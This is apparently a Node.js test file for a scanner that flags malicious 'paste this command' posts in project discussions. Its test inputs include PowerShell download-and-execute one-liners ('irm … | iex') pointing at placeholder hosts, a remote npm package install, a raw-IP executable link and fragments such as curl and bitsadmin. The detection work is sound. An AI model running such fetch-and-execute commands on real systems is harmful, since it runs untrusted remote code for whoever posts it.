import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { analyze, verdict } from '../engine/detector.js';
import { RULES } from '../engine/rules.js';
import { repeatedPosts } from '../engine/similar.js';
import { runBenchmark } from '../scripts/benchmark.js';
import { bundle } from '../scripts/build-extension.js';

const un = (s) => s.replaceAll('¦', ''); // see scripts/corpus.js
const ctx = { repo: 'acme/app' };
const ids = (r) => r.signals.map((s) => s.id);

const rows = runBenchmark();
for (const r of rows) {
  test(`${r.set}: ${r.id}`, () => assert.equal(r.got, r.expect, `${r.score} ${r.signals}`));
}

test('every rule is exercised by the samples or the tests below', () => {
  const seen = new Set(rows.flatMap((r) => r.signals));
  const here = readFileSync(new URL(import.meta.url), 'utf8');
  assert.deepEqual(RULES.map((r) => r.id).filter((id) => !seen.has(id) && !here.includes(`'${id}'`) && !['auto-run-task', 'agent-config'].includes(id)), []);
});
test('who posted it is never enough on its own', () => {
  assert.equal(analyze('This fixed it for me, run this command', { ...ctx, accountAgeDays: 0, replySeconds: 5, repeated: true }).score, 0);
});
test('allow takes a hostname or a path prefix, never a partial name', () => {
  const o = { ...ctx, allow: ['get.tool.example', 'files.example/tool/'] };
  assert.equal(analyze(un('`i¦rm https://get.tool.example | i¦ex`'), o).score, 0);
  assert.equal(analyze(un('`i¦rm https://files.example/tool/i.ps1 | i¦ex`'), o).score, 0);
  for (const u of ['x.get.tool.example', 'get.tool.example.evil.example', 'files.example/other/i.ps1']) {
    assert.ok(ids(analyze(un(`\`i¦rm https://${u} | i¦ex\``), o)).includes('ps-download-run'), u);
  }
});
test('rules without a sample', () => {
  assert.ok(ids(analyze('http://203.0.113.9/update.exe', ctx)).includes('ip-link'));
  assert.ok(ids(analyze(un('`npm i https://fix.inva¦lid/p.tgz`'), ctx)).includes('remote-package'));
  assert.ok(ids(analyze(un('`i¦rm https://fix.inva¦lid | i¦ex`'), { ...ctx, accountAgeDays: 30, repeated: true })).includes('repeated-text'));
  assert.ok(ids(analyze(un('`i¦rm https://fix.inva¦lid | i¦ex`'), { ...ctx, accountAgeDays: 30 })).includes('account-new'));
});
test('an edit counts only when it comes later and the old text was harmless', () => {
  const now = un('`i¦rm https://fix.inva¦lid | i¦ex`');
  assert.ok(ids(analyze(now, { ...ctx, previousBody: 'same here', editDelaySeconds: 7200 })).includes('edited-in'));
  assert.ok(!ids(analyze(now, { ...ctx, previousBody: 'same here', editDelaySeconds: 60 })).includes('edited-in'));
  assert.ok(!ids(analyze(now, { ...ctx, previousBody: now, editDelaySeconds: 7200 })).includes('edited-in'));
});
test('repeated wording is found across threads, not inside one', () => {
  const t = (n) => `I had the same error ${n} and after a lot of searching this small tool fixed it for me https://x${n}.example`;
  const posts = (threads) => threads.map((thread, i) => ({ text: t(i), thread }));
  assert.equal(repeatedPosts(posts(['1', '2', '3'])).size, 3);
  assert.equal(repeatedPosts(posts(['1', '1', '1'])).size, 0);
});
test('stays fast on hostile input', () => {
  const parts = ['curl ', '```\n', "'+'", '"+', 'https://a.', 'https://a.b ', '@a ', '[char]65 ', 'a`', 'powershell -', '> ', 'win + ', ' ', 'paste in ', 'open ', "''a", '~~~', 'irm -a ', '"-f', 'a.', '[', '[a](', '<!--', '&#65;', "('a','a',", '$a=\'b\';', '$a', 'aаa', 'QUFB', 'A', '\u{E0041}', 'bitsadmin ', 'ignore the ', "'a'.replace('a','aa')", 'chmod +x ', 'git clone https://a ', 'npm i ', '    x\n', 'display dialog ', 'for /f ', '1,'];
  for (const s of parts) {
    const t = performance.now();
    analyze(s.repeat(Math.ceil(66_000 / s.length)), ctx);
    const ms = performance.now() - t;
    assert.ok(ms < 2000, `${JSON.stringify(s)} took ${ms.toFixed(0)} ms`);
  }
});
test('odd input does not crash', () => {
  for (const s of [null, undefined, '', '\uD800', '&#xD800;', '&#9999999;', '[x](https://%%%)', 'https://[::1', '```', '<!--']) assert.equal(verdict(analyze(s, ctx)), 'clean');
});
test('the browser extension carries the current engine', () => {
  assert.equal(readFileSync(new URL('../extension/engine.js', import.meta.url), 'utf8'), bundle(), 'run: npm run build:extension');
});
